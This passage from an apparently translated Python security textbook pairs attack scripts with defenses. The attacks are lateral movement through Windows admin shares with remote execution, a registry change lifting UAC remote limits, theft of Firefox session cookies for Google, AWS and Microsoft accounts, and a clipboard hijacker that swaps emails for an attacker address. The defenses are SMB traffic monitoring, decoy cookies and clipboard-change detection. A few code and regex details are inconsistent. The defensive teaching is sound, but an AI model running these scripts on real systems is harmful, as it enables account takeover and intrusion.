    stats = getTimestamps(filename)
    if len(stats) == 0:
        return False # File deleted
    (ctime,mtime,atime) = stats
    if float(create) != float(ctime):
        return False    # File creation time is incorrect
    elif float(modify) != float(mtime):
        return False    # File modify time is incorrect
    elif float(access) != float(atime):
        return False    # File access time is incorrect
    return True
```

```
def checkDecoyFiles():
    with open("decoys.txt","r") as f:
        for line in f:
            vals = line.rstrip().split(",")
            if not checkTimestamps(vals[0],vals[1],vals[2],vals[3]):
                print("%s has modified attributes." % vals[0])

checkDecoyFiles()
```

所示的代码示例 `MonitorDecoyContent` 旨在监控 `decoys.txt` 中列出的一组文件。当这些诱饵文件被创建时，它们的创建、修改和访问时间也被记录在 `decoys.txt` 中。
当运行 `MonitorDecoyContent` 时，它使用 `pathlib` 模块访问与每个文件关联的统计信息。这些统计信息包括文件的创建、修改和访问时间。在 `checkTimestamps` 函数中，这些值与记录的值进行比较。如果存储的值与文件的计算值不匹配，则程序报告该文件已被篡改。

##### 创建诱饵内容

在我们能够使用存储的时间戳来监控诱饵文件是否被篡改之前，我们需要生成存储的时间戳。这里的代码示例 `CreateDecoyContent.py` 就是这样做的：

```
CreateDecoyContent.py
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def createDecoyFiles(filenames):
    with open("decoys.txt","w") as f:
```

## 总结

本章我们探讨了攻击者在目标环境中执行发现操作的一些方法。代码示例展示了如何使用Python代码来自动化并简化发现过程。

本章前半部分聚焦于用户账户发现。攻击性代码收集了关于用户账户的易获取数据，而防御性代码则监控针对诱饵账户和特权账户的登录尝试。

第二个攻击性代码示例展示了如何使用Python通过正则表达式和文件解析在文件系统中搜索数据。这些探索性活动可以通过诱饵文件来检测，当攻击者访问这些文件时会触发警报。

## 建议练习

- 1. Windows事件日志中特殊登录事件包含与目标账户关联的权限。修改`DetectAdminLogin.py`以同时收集此信息。
- 2. Windows操作系统上的许多文件采用UTF-16LE编码而非UTF-8编码。更新`FileDiscovery.py`以支持这两种编码。
- 3. `FileDiscovery.py`包含针对几种敏感数据类型的正则表达式。为其他结构化良好的数据类型（如支付卡数据）开发正则表达式，并将其集成到代码中。
- 4. 目前，`FileDiscovery.py`仅处理几种类型的文件。扩展解析器以包含其他常见文件类型。

# 第9章
## 横向移动

MITRE ATT&CK框架的各个阶段主要关注于在目标系统上获得初始立足点并收集其可用信息。在本章中，我们将开始探讨如何扩展这一立足点，并在目标网络中横向移动以实现我们的总体目标。

横向移动是MITRE ATT&CK框架中最小的战术之一。如图9.1所示，它包含九个技术，共计18个子技术。

![](img/975d8ca5deab1803e374b8e58d3ffddc_162_0.png)

在本章中，我们将重点关注远程服务和使用替代认证材料技术。更具体地说，我们将探讨如何利用Python来利用Windows上的网络文件共享，以及从浏览器窃取网络会话Cookie。

本章的代码示例档案可在https://www.wiley.com/go/pythonforcybersecurity找到，包含以下示例代码文件：

- RemoteServices.py
- DetectSMB.py
- WebSessionCookieHijack.py
- CreateFakeCookie.py
- DetectDecoyCookies.py

### 远程服务

存在几种不同的远程服务，为用户提供对其系统的远程访问，也为管理员提供远程管理。其中一些服务旨在远程控制计算机，例如RDP和SSH。其他服务则旨在提供对特定功能或文件的访问。

Windows网络共享旨在提供对系统上文件的远程访问。虽然Windows机器上的任何文件夹都可以设置为通过网络共享，但某些共享是默认存在的。这些管理共享为授权访问的用户提供了广泛的访问权限。

#### 利用Windows管理共享

Windows管理共享旨在允许系统管理员完全远程访问计算机的文件系统。管理共享允许管理员访问、编辑和执行远程机器上的文件。

```python
# RemoteServices.py

import os, winreg, shutil
from pypsexec.client import Client

def accessAdminShare(computerName, username, executable):
    remote = r""+computerName+"\Admin$"
    local = "Z:"
    remotefile = local + ""+executable
    os.system("net use "+local+" "+remote+" /USER:"+username)
    shutil.copy(executable, remotefile)
    os.system("net use "+local+" /delete")

timeout = 1
def executeRemoteScript(computerName, username, password, exe, args):
    c = Client(computerName, username=username, password=password)
    c.connect()
    try:
        c.create_service()
        stdout, _, _ = c.run_executable(exe, arguments=args, timeout_seconds=timeout)
        print(stdout)
    finally:
        c.remove_service()
        c.disconnect()

computerName = ""
username = ""
password = ""
accessAdminShare(computerName, username, r"malicious.py")
executeRemoteScript(computerName, username, password, "cmd.exe", "pwd")
```

代码示例RemoteService.py利用Windows管理共享进行横向移动。运行此代码需要访问目标系统上的管理员级账户。这可以通过泄露的凭据或访问具有管理员权限的域级账户来实现。

##### 启用对管理共享的完全访问

Windows管理共享仅对列为本地管理员组成员的用户可访问。但是，默认情况下，由于Windows用户访问控制（UAC）的远程限制，本地管理员远程访问文件共享时不会具有完全的管理员级访问权限。

位于HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System的Windows注册表值管理这些限制。如果LocalAccountTokenFilterPolicy值设置为1，则启用对管理共享的完全访问（包括管理员级权限）。

以下代码片段启用对本地机器的远程管理员级访问：

```python
reg = winreg.HKEY_LOCAL_MACHINE
regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System"
winreg.ConnectRegistry(computerName, winreg.HKEY_LOCAL_MACHINE)
key = winreg.OpenKey(reg, regpath, 0, access=winreg.KEY_WRITE)
winreg.SetValueEx(key, "LocalAccountTokenFilterPolicy", 0, winreg.REG_DWORD, 1)
# Reboot needed
```

运行此代码需要管理员级权限（即管理员命令提示符），因为它需要修改HKEY_LOCAL_MACHINE注册表配置单元中的值，该配置单元包含整个系统的配置信息。代码执行后，需要重新启动才能生效。

Windows管理共享名为ADMIN$，以$结尾。这表明它是一个隐藏共享，不会出现在网络共享的远程扫描中。但是，活动共享可以在本地机器上使用net share命令列出，如下所示：

```
>net share

Share name    Resource            Remark

-------------------------------------------------------------------------------
C$            C:\                 Default share
IPC$                                Remote IPC
ADMIN$        C:\WINDOWS          Remote Admin
The command completed successfully.
```

如图所示，本地机器有三个活动的隐藏共享：C$、IPC$和ADMIN$。具有必要权限的管理员可以远程访问这些共享。

##### 通过管理共享传输文件

Windows管理共享——以及任何网络共享——都可以由具有正确权限的用户映射到本地机器上的驱动器盘符。这使其可以像机器上的任何其他驱动器一样被访问。

函数accessAdminShare使用os.system和net use命令将目标共享映射到驱动器盘符Z:。完成此操作后，它将一个Python文件复制到名为malicious.py的共享中，然后取消共享驱动器的映射。

##### 在管理共享上执行命令

net use命令允许访问或复制远程机器上的文件。使用psexec或Python的pypsexec模块，也可以在远程机器上运行命令。

executeRemoteScript函数运行用户提供的命令。在本例中，该命令启动cmd.exe并运行pwd命令以打印远程系统上的当前工作目录。

##### 运行代码

RemoteServices.py使用管理共享，因此需要管理员级权限。在管理员命令提示符中运行代码应产生类似以下的结果：

```
>python RemoteServices.py
The command completed successfully.
```

#### 防御者的管理员共享管理

在上一节中，我们探讨了Windows管理共享以及通过网络共享的任何文件夹如何可能被攻击者滥用。在本节中，我们将探讨检测此类滥用的潜在技术。

对抗这些共享文件夹滥用的最简单对策是完全禁用它们。如果无法禁用，则可以通过监控网络流量来检测滥用行为。

对网络共享的远程访问是通过服务器消息块（SMB）协议执行的。通过监控网络中的SMB流量，可以检测对这些共享目录的潜在滥用。

## DetectSMB.py

```python
from scapy.all import *
import re,struct

def processPacket(p):
    if not p.haslayer(SMB2_Header):
        return
    cmd = p[SMB2_Header].Command
    if cmd in [1280]:
        d = p[Raw].load.decode("utf-16")
        matches = re.findall("[ --]*[.][ --]*",d)
        if matches:
            print("File operation detected: %s" % matches)
    elif cmd == 256:
        load = p[Raw].load
        try:
            ind = load.index(bytes("NTLMSSP","utf-8"))
        except:
            return
        if ind > -1 and load[ind+8] == 3:
            nameLen = struct.unpack("<h", load[ind+36:ind+38])[0]
            offset = ind+struct.unpack("<hh", load[ind+40:ind+44])[0]
            username = load[offset:offset+nameLen].decode("utf-16")
            print("Account access attempt: %s" % username)

sniff(offline="SMB.pcapng", prn=processPacket)
```

代码示例DetectSMB.py使用scapy监控网络中的SMB流量。然后可以解析这些流量，获取有关SMB使用方式的有用信息。

##### 监控文件操作

RemoteServices执行的第一个操作是将文件上传到管理共享。图9.2显示了Wireshark中包含文件操作的示例数据包。

![](img/975d8ca5deab1803e374b8e58d3ffddc_167_0.png)

在图中，Command的值为0x5，这是文件创建的代码。然而，它存储为16位小端值（05 00）。scapy将其误读为大端值，因此在查看SMB2 Header中的Command值时，值1280表示Create命令。

在图中，我们还看到会话期间正在创建的文件的名称：malicious.py。虽然这在Wireshark中被清晰地分解出来，但scapy没有这样做。但是，我们仍然可以在数据包负载（p[Raw].load）中访问请求的主体。

此负载的内容以UTF-16编码，因此解码后会产生我们可以搜索的ASCII字符串。使用正则表达式，我们可以搜索看起来像文件名的内容，如果找到则打印出来。

使用的正则表达式是`[ ~~]*[-.][ ~~]*`。它搜索一系列可打印字符、一个句点和另一系列可打印字符。在ASCII中，空格是第一个可打印字符，波浪号（~）是最后一个，因此范围`[ ~~]`匹配任何可打印字符。

##### 检测认证尝试

RemoteServices.py程序还使用pypsexec在远程系统上执行命令。虽然用于此操作的流量是加密的，但我们可以查找通过SMB进行的登录尝试。

图9.3显示了一个SMB会话设置数据包。同样，虽然它存储为小端1，但scapy将其解释为256。

![](img/975d8ca5deab1803e374b8e58d3ffddc_168_0.png)

在此图中，我们看到用户名为Howard。此值的长度为12，从NTLM安全服务提供程序（NTLMSSP）结构的开头偏移量为120。由于scapy没有为我们分解这些数据包字段，我们需要自己在数据包中查找用户名。

NTLMSSP结构以文本NTLMSSP开头，使其在数据包负载中易于找到。调用index函数可产生此字符串从数据包负载开头的偏移量。

如果此索引为非负数（意味着字符串存在）且其后的字节值为3（表示这是NTLM认证消息），则我们开始搜索用户名。

在NTLMSSP结构中，用户名长度字段位于NTLMSSP标签后36字节处，用户名偏移量位于其后40字节处。调用struct将这些值从小端转换为大端，产生Wireshark捕获中显示的值12和120。

通过此偏移量和长度，我们可以从数据包负载中提取用户名。与其他值一样，这是UTF-16编码的，因此在打印前需要解码。

##### 运行代码

DetectSMB当前配置为处理SMB.pcapng中的流量捕获。在此数据包捕获所在的同一文件夹中运行代码，将产生类似于以下内容的结果：

```
>python DetectSMB.py
Account access attempt: Howard
File operation detected: ['malicious.py']
File operation detected: ['malicious.py']
File operation detected: ['Desktop.ini']
File operation detected: ['malicious.py8']
File operation detected: ['AutoRun.inf']
File operation detected: ['malicious.py']
File operation detected: ['malicious.py']
Account access attempt: Howard
```

这些结果显示了文件操作和后续命令的认证。此外，显示了多个文件操作，表明malicious.py和其他文件在远程系统上被创建。

### 使用替代认证材料

对系统进行认证的标准方式是通过用户名和密码、智能卡和PIN等。然而，这些认证方式可能很繁琐，因此在初始认证后，许多系统使用替代认证材料来存储已认证用户的会话状态。

这些替代认证介质的示例包括哈希、Kerberos票证、访问令牌和Web会话Cookie。在本节中，我们将探讨如何使用Python从浏览器缓存中提取会话Cookie。

#### 收集Web会话Cookie

Web会话Cookie旨在使网站更易于使用。浏览器可以存储认证信息，并将其与后续请求一起发送，而不是要求用户重新认证网站上的每个页面或每个会话。

```python
# WebSessionCookieHijack.py

import sqlite3,os

profile = ""
username = ""
firefoxPath = os.path.join(
    "C:\Users",
    username,
    "AppData\Roaming\Mozilla\Firefox\Profiles",
    profile,
    "cookies.sqlite")

conn = sqlite3.connect(firefoxPath)
c = conn.cursor()
c.execute("SELECT * FROM moz_cookies")

data = c.fetchall()


# Source: https://embracethered.com/blog/posts/passthecookie/
cookies = {
    ".amazon.com": ["aws-userInfo", "aws-creds"],
    ".google.com": ["OSID", "HSID", "SID", "SSID", "APISID", "SAPISID",
                    "LSID"],
    ".microsoftonline.com": ["ESTSAUTHPERSISTENT"],
    ".facebook.com": ["c_user","cs"],
    ".onelogin.com": ["sub_session_onelogin.com"],
    ".github.com": ["user_session"],
    ".live.com": ["RPSSecAuth"],
    ".fake.com": ["name"]
}
for cookie in data:
    for domain in cookies:
        if cookie[4].endswith(domain) and cookie[2] in cookies[domain]:
            print("%s %s %s" % (cookie[4], cookie[2],cookie[3][:20]))
```

## 第9章 ■ 横向移动

在系统上存储认证信息的问题在于，攻击者可能能够访问它。代码示例`WebSessionCookieHijack.py`从Firefox的缓存中收集某些会话Cookie。然后这些Cookie可用于获得对用户帐户的未授权访问。

##### 访问Web会话Cookie

Firefox支持在单个Windows用户帐户内使用多个不同的用户配置文件。每个配置文件的Cookie单独存储，因此需要知道目标配置文件的名称。可以通过在Firefox搜索栏中输入`about:profiles`或在Windows上的用户目录中访问`AppData\Roaming\Mozilla\Firefox\Profiles\`来找到配置文件名称。

与之前讨论的Google Chrome密码类似，Firefox将Cookie信息存储在SQLite数据库中。在Windows上，此数据库位于`C:\Users\<Username>\AppData\Roaming\Mozilla\Firefox\Profiles\<profile>\cookies.sqlite`。

与Chrome密码不同，Firefox中的Cookie未加密存储。使用Python的`sqlite3`库，可以连接到Cookie数据库，并使用查询`SELECT * FROM moz_cookies`提取所有Cookie。

`moz_cookies`表包含多个列，但最重要的列包括以下内容：

- **name**：Cookie的名称（cookie[2]）
- **value**：Cookie的值（cookie[3]）
- **host**：Cookie使用的域（cookie[4]）

由于系统上可能存储大量Cookie，因此代码专注于高价值Cookie，例如与社交媒体和云服务相关的Cookie。这些Cookie的域和名称包含在cookies字典中。

从SQLite数据库中提取数据后，代码遍历Cookie并检查每个Cookie是否为目标Cookie之一。如果是，则打印Cookie的域、名称和值。

##### 运行代码

出于显示目的，当前代码编写为仅打印每个Cookie的前20个字符。如果需要，请更改此设置，然后运行代码以产生类似于以下内容的结果：

```
>python WebSessionCookieHijack.py
chat.google.com 0SID BQgWWRGwUyEkwJNicPt-
.google.com SID BAgWWb29tpC0_DjNLPFd
.google.com HSID AoH7krPaaCt1LVLIZ
.google.com SSID AKM3y4PcbtdnPdFMi
```

.google.com APISID WtE8yWFcVuokp6Vh/A6V
.google.com SAPISID q4UraZEf7oSoZnXj/AoR
mail.google.com OSID BAgWWd3i_M8YbRT_QMrm
admin.google.com OSID BAgWWfjxf6Vdgg7QF3YO
accounts.google.com LSID ah|doritos|o.admin.g
mail-settings.google.com OSID BAgWWIZV28xKaIcutMD
myaccount.google.com OSID BAgWWR84VZHw67ibFhWX
calendar.google.com OSID BQgWWcHNLjZW3o3I4vID
.amazon.com aws-userInfo %7B%22arn%22%3A%22ar
.signin.aws.amazon.com aws-creds LYvIj64cpu3C0-FaNQiA
east-2.console.aws.amazon.com aws-creds eyJ2IjoyLCJI1IjoiZ2E1
east-2.console.aws.amazon.com aws-creds eyJ2IjoyLCJI1Ijoialow
phd.aws.amazon.com aws-creds eyJ2IjoyLCJI1IjoiYWlZ
.login.microsoftonline.com ESTSAUTHPERSISTENT 0.AW8ATyT-JA6J70a-L6

示例输出显示系统上存在多个目标Cookie。这些Cookie随后可以被插入到对这些服务的请求中，从而以账户所有者的身份登录。

#### 创建欺骗性Web会话Cookie

Cookie是许多网站正常运作的合法组成部分，因此在某些情况下，限制或消除其使用并非可行选项。一种替代解决方案是监控这些Cookie是否被攻击者访问和滥用。

##### 创建诱饵Cookie

如果频繁使用Firefox，监控对Firefox Cookie数据库文件的访问是不可持续的。然而，通过创建诱饵Cookie并监控其使用情况，可以检测攻击者是否正在访问和滥用它们。

```python
# CreateFakeCookie.py

import os, sqlite3, time
from datetime import datetime, timedelta

user = ""
profile = ""
firefoxPath = os.path.join(
    "C:\Users",
    user,
    "AppData\Roaming\Mozilla\Firefox\Profiles",
    profile,
    "cookies.sqlite")

def createFakeCookie(name, value, host, path):
    exp = datetime.now() + timedelta(weeks=4)
    expiry = time.mktime(exp.timetuple())
    dt = datetime.now()
    lastAccessed = time.mktime(dt.timetuple()) * 1e6 + dt.microsecond
    creationTime = time.mktime(dt.timetuple()) * 1e6 + dt.microsecond
    query = "INSERT INTO moz_cookies ('name','value','host','path',\n    'expiry','lastAccessed','creationTime','isSecure','isHttpOnly',\n    'schemeMap') VALUES ('%s','%s','%s','%s','%d','%d','%d','%d',\n    '%d','%d');" % (name, value, host, path, expiry, lastAccessed,\n    creationTime, 0, 0, 2)

    conn = sqlite3.connect(firefoxPath)
    c = conn.cursor()
    c.execute(query)
    conn.commit()
    c.close()
    return

createFakeCookie("name", "ASDF", ".fake.com", "/")
```

代码示例 `CreateFakeCookie.py` 将欺骗性Cookie插入Firefox的数据库。执行此操作的第一步是识别 `moz_cookies` 表中的列。这可以通过以下代码完成：

```python
conn = sqlite3.connect(firefoxPath)
c = conn.cursor()
res = c.execute("SELECT name FROM PRAGMA_TABLE_INFO('moz_cookies');")
res.fetchall()[
    ('id',),
    ('originAttributes',),
    ('name',),
    ('value',),
    ('host',),
    ('path',),
    ('expiry',),
    ('lastAccessed',),
    ('creationTime',),
    ('isSecure',),
    ('isHttpOnly',),
    ('inBrowserElement',),
    ('sameSite',),
    ('rawSameSite',),
    ('schemeMap',)]
```

在这些值中，`name`、`value` 和 `host` 是最重要的设置项。其他一些值有可接受的默认值，而另一些则默认为 `Null`。

`createFakeCookie` 函数创建假Cookie并将其插入Mozilla的Cookie数据库。`name`、`value` 和 `host` 作为参数提供，代码使用 `datetime` 和 `time` 模块计算所需的时间戳。其余值设置为 `moz_cookies` 表中的常用值。

定义将Cookie插入表的查询后，使用Python的 `sqlite3` 模块执行该查询。如果成功，应该会存在一个属于域名 `.fake.com`、名为 `name`、值为 `ASDF` 的Cookie。

##### 监控诱饵Cookie的使用

欺骗性Cookie本身只会浪费攻击者的时间，因为他们试图使用假Cookie登录在线服务。然而，这些Cookie也可用于检测攻击者是否访问了Firefox的Cookie缓存。

```python
# DetectDecoyCookies.py

from scapy.all import *
from scapy.layers.http import *

decoy_domains = [".fake.com"]

def processHTTP(p):
    if p.haslayer(HTTPRequest):
        if p[HTTPRequest].Cookie:
            host = p[HTTPRequest].Host.decode()
            decoy = [host.endswith(d) for d in decoy_domains]
            if True in decoy:
                print("Request to decoy domain %s from %s" %
                      (host, p[IP].src))

sniff(offline="decoyCookie.pcap", prn=processHTTP)
```

代码示例 `DetectDecoyCookies.py` 使用 `scapy` 监控网络流量中已知的诱饵Cookie。如果HTTP请求包含Cookie，则会检查关联的主机名是否在诱饵域名列表中。
如果请求的域名带有诱饵Cookie，则会打印主机名和客户端IP地址。如果检测到任何内容，则意味着与诱饵Cookie存储在同一Firefox Cookie缓存中的任何其他Cookie也可能已泄露。

##### 运行代码

在使用 `CreateFakeCookie.py` 创建假Cookie之前，请编辑代码以设置 `username` 和 `profile` 变量。设置好用户名和配置文件后，运行 `CreateFakeCookie.py`。如果没有产生输出，则代码运行正确。
要查看修改后Cookie的结果，请再次运行 `WebSessionCookieHijack.py`。这应该会产生类似以下的输出：

```
>python WebSessionCookieHijack.py
chat.google.com OSID BQgWWRGwUyEkwJNicPt-
.google.com SID BAgWWb29tpC0_DjNLPFd
.google.com HSID AoH7krPaaCt1LVLIZ
.google.com SSID AKM3y4PcbtdnPdFMi
.google.com APISID WtE8yWFcVuokp6Vh/A6V
.google.com SAPISID q4UraZEF7oSoZnXj/AoR
mail.google.com OSID BAgWWd3i_M8YbRT_QMrm
admin.google.com OSID BAgWWfjxf6Vdgg7QF3YO
accounts.google.com LSID ah|doritos|o.admin.g
mail-settings.google.com OSID BAgWWIZV28xKaIcutMD
myaccount.google.com OSID BAgWWR84VZHw67ibFhWX
.amazon.com aws-userInfo %7B%22arn%22%3A%22ar
calendar.google.com OSID BQgWWcHNLjZW3o3I4vID
.login.microsoftonline.com ESTSAUTHPERSISTENT 0.AW8ATyT-JA6J70a-L6
.fake.com name ASDF
```

我们看到存在一个属于域名 `.fake.com` 的Cookie。这是由我们的代码生成的假Mozilla Cookie。该Cookie最终会过期，但也可以通过将相应的用户名和配置文件添加到 `CookieCleanup.py` 并运行它来移除。

现在，尝试在与 `decoyCookie.pcap` 文件相同的目录中运行 `DetectDecoyCookies`。它应该产生以下结果：

```
>python DetectDecoyCookies.py
Request to decoy domain www.fake.com from 192.168.50.209
```

如图所示，检测到一个包含诱饵Cookie的HTTP请求。然而，由于此数据仅对未加密的请求可见，因此该代码仅适用于HTTP流量，或在使用SSL检查来拦截和检查Web代理上的未加密流量时有效。

## 总结

横向移动通常是实现攻击者活动目标的关键部分。在本章中，我们探讨了如何利用网络文件共享和Web会话Cookie进行横向移动。

第一个代码示例展示了如何使用Python和SMB协议将恶意文件上传到远程共享并在远程系统上执行命令。相应的防御代码监控网络流量以发现这些活动的迹象。

本章的其余部分讨论了浏览器Cookie缓存。使用Python代码从Firefox的Cookie缓存中提取Cookie，并将欺骗性Cookie插入缓存，同时监控网络流量以检测其使用情况。

## 建议练习

1. `RemoteServices.py` 将恶意代码上传到网络共享。修改代码以在目标系统上运行此文件。
2. 编写代码以检测正在运行保存在共享驱动器中的可执行文件的进程。
3. 目前，`DetectSMB` 仅监控文件创建流量。修改代码以跟踪其他文件操作。
4. `WebSessionCookieHijack.py` 从Firefox提取Web会话Cookie。扩展代码以从其他浏览器（如Google Chrome）提取Cookie。

## 第10章
收集情报

数据收集是许多网络攻击活动的核心组成部分。它是数据泄露的主要目标，对勒索软件攻击的定向至关重要，并且有助于实施鱼叉式网络钓鱼和账户接管攻击。MITRE ATT&CK框架在其“收集”战术中涵盖了收集有用情报的各种方式。图10.1展示了该战术的17种技术。

![](img/975d8ca5deab1803e374b8e58d3ffddc_178_0.png)

图10.1：MITRE ATT&CK：收集

这些技术涵盖了情报收集的两个方面：收集数据的方法，以及自动化收集或为数据渗出做准备的流程。本章重点介绍第一类中的两种技术：剪贴板数据和电子邮件收集。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- ModifyClipboard.py
- MonitorClipboard.py
- LocalEmailFiles.py
- FindEmailArchives.py

### 剪贴板数据

对许多人来说，系统剪贴板对他们的计算机使用至关重要。能够从一个位置复制数据并粘贴到另一个位置，可以提高效率，并有助于减少因打字错误造成的错误。

因此，系统剪贴板通常包含敏感信息。通过监控剪贴板，攻击者无需搜索整个文件系统即可识别计算机上的有价值数据。此外，通过修改剪贴板的内容，攻击者可能能够窃取更多数据甚至金钱，方法是将复制到剪贴板的电子邮件或加密货币地址替换为攻击者自己的地址。

#### 从剪贴板收集数据

从任何应用程序都可以访问系统剪贴板。它被设计为系统资源，这使其既极其有用，又具有潜在危险。

```python
ModifyClipboard.py
import win32clipboard,re
from time import sleep

attacker_email = "attacker@evil.com"
emailregex = '^[a-z0-9]+[\._-]?[a-z0-9]+[@]\w+[\.]\w{2,3}$'

while True:
    win32clipboard.OpenClipboard()
    data = win32clipboard.GetClipboardData().rstrip()
    if (re.search(emailregex,data)):
        win32clipboard.EmptyClipboard()
        win32clipboard.SetClipboardText(attacker_email)
    win32clipboard.CloseClipboard()
    sleep(1)
```

代码示例 `ModifyClipboard.py` 旨在利用剪贴板进行数据收集。它监控剪贴板中的特定类型数据，然后将复制的值替换为攻击者选择的值。

##### 访问Windows剪贴板

Python的 `win32clipboard` 模块提供了读取和修改存储在Windows剪贴板中数据的能力。`ModifyClipboard` 使用该模块的几个函数来实现其目标，包括以下函数：

- **OpenClipboard**：此函数打开剪贴板以进行读取或编辑，并阻止修改剪贴板的内容，直到调用 `CloseClipboard`。
- **GetClipboardData**：此函数读取剪贴板的内容。格式取决于剪贴板内容的格式（文本、文件、图像等）。
- **EmptyClipboard**：此函数清空剪贴板的内容，并将所有权分配给打开剪贴板的窗口。
- **SetClipboardText**：此函数将提供的文本放入剪贴板。
- **CloseClipboard**：此函数关闭剪贴板，允许其他窗口访问它。

通过使用 `GetClipboardData` 定期轮询剪贴板的内容，攻击者可以确定是否有感兴趣的数据存储在剪贴板上。如果是这种情况，`ModifyClipboard` 会将该数据替换为攻击者提供的版本。

##### 替换剪贴板数据

实现此目标的第一步是确定剪贴板上的数据是否对攻击者 *感兴趣*。在代码示例中，`ModifyClipboard` 查找与电子邮件地址的简单正则表达式匹配的数据。

如果剪贴板包含电子邮件地址，则该地址将被替换为攻击者的电子邮件地址。虽然这个电子邮件地址显然是假的（`attacker@email1.com`），但攻击者可以使用相似的地址来避免检测。

例如，将任何使用 `company.com` 域名的电子邮件地址替换为 `cornpany.com` 域名的地址，发送者不太可能注意到。如果攻击者拥有 `cornpany.com` 域名，他们可以配置其邮箱以接受来自 `@company.com` 地址的所有邮件，确保他们收到任何意外发送给他们的消息。

##### 运行代码

在终端中，运行 `ModifyClipboard.py`。然后，复制看起来像电子邮件地址的数据（例如 `manager@company.com`）。复制数据后，粘贴复制的数据。如果代码有效，粘贴的结果应该是 `attacker@email.com`。

#### 防御者的剪贴板管理

防止系统剪贴板被滥用很困难，因为剪贴板被设计为计算机上运行的所有应用程序都可读写。检测应用程序通过从剪贴板读取来窃取敏感信息是不可行的。

```python
MonitorClipboard.py
import win32gui, win32api, ctypes
from win32clipboard import GetClipboardOwner
from win32process import GetWindowThreadProcessId
from psutil import Process

allowlist = []
def processEvent(hwnd, msg, wparam, lparam):
    if msg == 0x031D:
        try:
            win = GetClipboardOwner()
            pid = GetWindowThreadProcessId(win)[1]
            p = Process(pid)
            name = p.name()
            if name not in allowlist:
                print("Clipboard modified by %s" % name)
        except:
            print("Clipboard modified by unknown process")

def createWindow():
    wc = win32gui.WNDCLASS()
    wc.lpfnWndProc = processEvent
    wc.lpszClassName = 'clipboardListener'
    wc.hInstance = win32api.GetModuleHandle(None)
    class_atom = win32gui.RegisterClass(wc)
    return win32gui.CreateWindow(class_atom, 'clipboardListener',
        0, 0, 0, 0, 0, 0, 0, wc.hInstance, None)

def setupListener():
    hwnd = createWindow()
    ctypes.windll.user32.AddClipboardFormatListener(hwnd)
    win32gui.PumpMessages()

setupListener()
```

然而，监控对剪贴板的恶意修改是可能的。代码示例 `MonitorClipboard.py` 监听剪贴板内容的变化，并检查是哪个应用程序执行了更改。通过开发一个简单地合法使用剪贴板的应用程序白名单（网络浏览器、文本编辑器等），可以检测可能具有恶意性的异常修改。

##### 监控剪贴板

上一节中的 `ModifyClipboard` 代码示例使用无限循环来监控剪贴板内容的变化。虽然这是一种选择，但这并不是实现此目标的最佳方式。Windows使用消息来通知应用程序全局事件（例如系统剪贴板的更改）。通过创建一个窗口并订阅此消息源，应用程序可以在剪贴板内容更改时收到通知，而不是不断轮询它。监听消息需要一个窗口，该窗口由 `createWindow` 函数创建。请注意，此函数包含一个名为 `lpfnWndProc` 的变量，它指向代码中的 `processEvent` 函数。然后，可以使用此窗口的句柄调用 `ctypes.windll.user32` 模块中的 `AddClipboardFormatListener` 来设置监听器。调用 `PumpMessages` 然后处理消息，并将任何接收到的消息发送到 `processEvent` 函数。

##### 处理剪贴板消息

`AddClipboardFormatListener` 函数将窗口添加到接收有关剪贴板操作消息的窗口列表中。所讨论的Windows消息称为 `WM_CLIPBOARDUPDATE`，它包含四个字段：

- **hwnd**：接收消息的窗口的句柄
- **msg**：`WM_CLIPBOARDUPDATE` 的消息代码（0x031D 或 797）
- **wparam**：未使用，应为零
- **lparam**：未使用，应为零

`MonitorClipboard` 中的 `processEvent` 函数将接收这四个参数，但只需要消息代码。如果代码等于 0x031D，则剪贴板的内容已被修改。

##### 识别剪贴板所有者

修改剪贴板的内容需要调用 `EmptyClipboard`，该函数将调用它的窗口指定为新的剪贴板所有者。调用 `GetClipboardOwner` 将返回指向新所有者窗口的句柄。

Python的`win32process`模块包含一个`GetWindowThreadProcessID`函数，该函数将返回拥有该窗口的线程ID和进程ID。访问结果中的第二个元素（索引1处）将提供进程ID。

最后，Python的`psutil`模块通过定义一个`Process`对象并调用其`name`函数，使得根据进程ID查找进程名称成为可能。然后，可以将进程名称与允许列表进行比较，如果名称不在允许列表中，则触发警报。

##### 运行代码

要测试代码，请在一个终端窗口中运行`MonitorClipboard`代码。在第二个窗口中，运行`ModifyClipboard`代码并复制一个会导致剪贴板内容更改的地址。

理想情况下，`MonitorClipboard`代码应显示修改了代码的进程名称（即`ModifyClipboard`进程）。然而，在某些情况下，`GetClipboardOwner`函数会失败。

如果出现这种情况，代码将打印`Clipboard modified by unknown process`。这种情况自动被视为可疑，因为合法访问剪贴板的应用程序（浏览器、文本编辑器等）不会导致此失败。

### 电子邮件收集

对于在目标环境中收集情报的攻击者来说，电子邮件可能是一个宝库。电子邮件账户通常包含敏感信息，并提供对用户通信的洞察，这些信息可用于指导鱼叉式网络钓鱼攻击。

虽然现在许多人使用网络邮件服务，但桌面电子邮件应用程序仍然很常见。这些电子邮件客户端通常会缓存电子邮件数据以供离线使用，这使得拥有目标系统访问权限的攻击者可以获取这些数据。

#### 收集本地电子邮件数据

Microsoft Outlook是一款广泛使用的电子邮件客户端。该软件使用两种相关的文件格式来缓存电子邮件数据：

- **Outlook数据文件（PST）：** 用于存储备份电子邮件
- **离线Outlook数据文件（OST）：** 用于提供对电子邮件的离线访问

能够访问这些本地电子邮件缓存的攻击者可以搜索其内容，寻找敏感且有价值的信息。

## LocalEmailFiles.py

```python
from libratom.lib.pff import PffArchive

filename = "sample.pst"
archive = PffArchive(filename)

for folder in archive.folders():
    if folder.get_number_of_sub_messages() != 0:
        for message in folder.sub_messages:
            print("Sender: %s" % message.get_sender_name())
            print("Subject: %s" % message.get_subject())
            print("Message: %s" % message.get_plain_text_body())
```

代码示例LocalEmailFiles.py旨在提取和分析Outlook PST文件的内容。Outlook文件通常位于`C:\Users\<username>\Documents\Outlook Files`。

##### 访问本地电子邮件缓存

Microsoft文档记录了Outlook的OST和PST文件格式。虽然可以编写解析器来读取它们，但Python的libratom模块提供了一个。安装libratom需要安装Microsoft Visual C++构建工具，如libratom文档（https://github.com/libratom/libratom#windows-environment-setup）中所述。

在PFFArchive实例中打开PST或OST文件后，可以轻松搜索其内容。folders函数为存档中的文件夹创建一个迭代器，对于每个文件夹，可以使用sub_messages遍历其内容。

